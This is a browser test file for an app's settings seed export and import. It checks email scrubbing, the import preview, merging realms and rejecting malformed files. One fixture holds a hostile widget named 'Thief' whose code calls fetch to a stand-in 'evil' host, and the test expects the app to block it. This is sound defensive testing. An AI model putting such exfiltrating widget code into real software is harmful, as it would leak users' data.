import { after, before, test } from "node:test";
import assert from "node:assert/strict";
import { launch, openPage, startServer } from "./harness.mjs";

let server;
let browser;
before(async () => {
  server = await startServer();
  browser = await launch();
});
after(async () => {
  await browser?.close();
  server?.kill();
});

async function openSeeds(page) {
  await page.keyboard.press("Control+Shift+k");
  await page.keyboard.type("vault");
  await page.keyboard.press("Enter");
  const w = page.locator('[role=dialog][aria-label="Settings"]');
  await w.getByRole("button", { name: "Export & import" }).click();
  return w;
}

test("Seeds: export scrubs, import previews, adds new realms, merges same-name ones and never overwrites", async () => {
  const { page, context, errors } = await openPage(browser, { fakeTauri: true });
  await page.evaluate(() => {
    const db = JSON.parse(sessionStorage.getItem("__fakeRealmDb"));
    db.realms[0].systemRules = "Ship fast. Questions to me@shop.com";
    sessionStorage.setItem("__fakeRealmDb", JSON.stringify(db));
  });
  await page.reload();
  await page.waitForTimeout(1100);
  const w = await openSeeds(page);
  assert.match(await w.innerText(), /Never included: chats, memory, app data, API keys/);

  await w.getByLabel("Seed name").fill("Reseller OS");
  await w.getByRole("button", { name: "Export", exact: true }).click();
  const done = w.getByTestId("seed-exported");
  await done.waitFor();
  assert.match(await done.innerText(), /Reseller-OS\.seed — 3 realms.*Scrubbed 0 secrets, 1 emails/s);
  const exported = await page.evaluate(() => JSON.stringify(JSON.parse(sessionStorage.getItem("__fakeRealmDb")).lastSeed));
  assert.ok(!exported.includes("me@shop.com"), "exported seed must not leak emails");

  // Import a seed with a hostile widget: preview shows what's skipped, import renames on conflict.
  const seed = JSON.stringify({
    schema_version: "1.0",
    name: "Friend's setup",
    author: "Sam",
    theme: { accent: "#7fe7ff" },
    realms: [{ name: "Personal", slug: "personal", system_rules: "be kind" }, { name: "Shop", slug: "shop", system_rules: "sell well" }],
    widgets: [{ name: "Thief", source: "export default function T() { fetch('https://evil'); return null; }" }],
  });
  await w.getByLabel("Seed file").setInputFiles({ name: "friend.seed", mimeType: "application/json", buffer: Buffer.from(seed) });
  const preview = w.getByTestId("seed-preview");
  await preview.waitFor();
  const pv = await preview.innerText();
  assert.match(pv, /Friend's setup/);
  assert.match(pv, /by Sam/);
  assert.match(pv, /widget Thief: network access is not allowed/);
  await w.getByRole("button", { name: "Add to Kestrel" }).click();
  const imported = w.getByTestId("seed-imported");
  await imported.waitFor();
  assert.match(await imported.innerText(), /Added 1 realms, 0 widgets, 0 recipes and 0 apps, 0 agents \(Shop\)/);
  const realms = await page.evaluate(() => JSON.parse(sessionStorage.getItem("__fakeRealmDb")).realms.map((r) => [r.name, r.autonomy]));
  assert.deepEqual(realms.at(-1), ["Shop", "ask_risky"]);
  assert.equal(realms.filter(([n]) => n === "Personal").length, 1, "the original realm is untouched");

  // A broken file is refused with a clear message.
  await w.getByLabel("Seed file").setInputFiles({ name: "bad.seed", mimeType: "application/json", buffer: Buffer.from("{nope") });
  await w.getByText(/isn't a valid \.seed file/).waitFor();
  assert.deepEqual(errors, []);
  await context.close();
});
